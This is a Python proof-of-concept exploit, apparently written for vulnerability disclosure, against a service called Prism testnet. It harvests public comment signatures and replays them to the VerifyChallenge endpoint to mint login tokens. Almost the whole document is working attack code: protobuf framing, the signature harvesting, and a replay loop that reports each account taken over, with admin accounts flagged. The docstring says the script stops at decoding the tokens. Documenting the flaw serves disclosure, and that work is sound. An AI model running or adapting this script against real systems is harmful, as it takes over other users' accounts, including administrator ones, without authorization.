#!/usr/bin/env python3
"""
Prism testnet — authentication bypass / account takeover via signature replay.

Root cause: api.ApiAuth/VerifyChallenge authenticates a request if the supplied
`sig` is a valid signature over keccak256(`payload`) by the key that controls
`accountId`. It does NOT verify that `payload` equals a fresh, server-issued,
single-use challenge. GetChallenge also returns a STATIC value per account
(never rotates), so nothing about the challenge is enforced on verify.

api.ApiServicePublic/GetComments is unauthenticated and returns, for every
comment, the author's accountId, the comment `content`, and the secp256k1 `sig`
over keccak256(content) -- the exact shape VerifyChallenge accepts.

=> Any account that has ever posted a comment can be logged into by anyone,
   using only public data, with no private key. One harvested account carries
   roles:["ADMIN"].

This PoC harvests public comment signatures and replays them to mint JWTs.
It stops at proving authentication (decodes the minted token); it does not use
the tokens to perform any action.
"""
import base64, struct, requests, json, re

BASE = "https://testnet.prism.market"

def _len(n):
    o=b""
    while True:
        x=n&0x7f; n>>=7; o+=bytes([x|(0x80 if n else 0)])
        if not n: break
    return o
def fstr(no,s):
    b=s.encode() if isinstance(s,str) else s
    return bytes([(no<<3)|2])+_len(len(b))+b
def fvar(no,v):
    o=bytes([(no<<3)|0])
    while True:
        x=v&0x7f; v>>=7; o+=bytes([x|(0x80 if v else 0)])
        if not v: break
    return o
def frame(m): return base64.b64encode(b"\x00"+struct.pack(">I",len(m))+m).decode()
def unframe(body):
    out=b""; i=0
    while i+5<=len(body):
        flag=body[i]; ln=struct.unpack(">I",body[i+1:i+5])[0]; i+=5
        if flag==0: out+=body[i:i+ln]
        i+=ln
    return out
def call(svc,method,msg):
    h={"Content-Type":"application/grpc-web-text","X-Grpc-Web":"1","Accept":"application/grpc-web-text"}
    r=requests.post(f"{BASE}/api.{svc}/{method}",headers=h,data=frame(msg),timeout=20)
    body=base64.b64decode(r.content) if r.content else b""
    return r.headers.get("grpc-status"), r.headers.get("grpc-message",""), r.headers.get("authorization"), body
def walk(d):
    i=0; out=[]
    def rv(d,i):
        v=0;s=0
        while True:
            b=d[i];i+=1;v|=(b&0x7f)<<s
            if not(b&0x80):break
            s+=7
        return v,i
    while i<len(d):
        try: tag,i=rv(d,i)
        except IndexError: break
        fn=tag>>3; wt=tag&7
        if wt==2:
            ln,i=rv(d,i); out.append((fn,d[i:i+ln])); i+=ln
        elif wt==0:
            v,i=rv(d,i); out.append((fn,v))
        elif wt==5: i+=4
        elif wt==1: i+=8
        else: break
    return out
def jwt_claims(tok):
    p=tok.replace("Bearer ","").strip().split(".")
    pad=lambda x: base64.urlsafe_b64decode(x+"="*(-len(x)%4))
    return json.loads(pad(p[1]))

# 1) harvest public comments (unauth) for a known market
MARKET="019ef2f6-0e7e-749e-8a19-6a5c099c145b"
st,gm,_,body=call("ApiServicePublic","GetComments",fstr(1,MARKET)+fvar(2,50))
top=walk(unframe(body))
harvested=[]
for fn,val in top:
    if not isinstance(val,bytes): continue
    d={f:v for f,v in walk(val)}
    acct=d.get(1,b"")
    if isinstance(acct,bytes) and acct.startswith(b"0.0."):
        content=d.get(2,b"").decode(errors="replace")
        sig=d.get(3,b"").decode(errors="replace")
        if 5 <= len(content) <= 256 and re.fullmatch(r"[A-Za-z0-9+/=]{10,}", sig):
            harvested.append((acct.decode(), content, sig))
print(f"[*] harvested {len(harvested)} replayable (accountId, content, sig) tuples from public GetComments\n")

# 2) replay each into VerifyChallenge -> mint JWT (no private key used)
def verify(acct, payload, sig, net="testnet"):
    cr=fstr(1,acct)+fstr(2,net)
    msg=fstr(1,sig)+fstr(2,payload)+(bytes([(3<<3)|2])+_len(len(cr))+cr)
    return call("ApiAuth","VerifyChallenge",msg)

for acct, content, sig in harvested:
    _,gm,authz,_=verify(acct, content, sig)
    if authz:
        cl=jwt_claims(authz)
        flag=" <<< ADMIN" if cl.get("roles") else ""
        print(f"[+] TAKEOVER {acct}: JWT minted  roles={cl.get('roles')}  exp={cl.get('exp')}{flag}")
    else:
        print(f"[-] {acct}: not minted ({gm[:50]})")
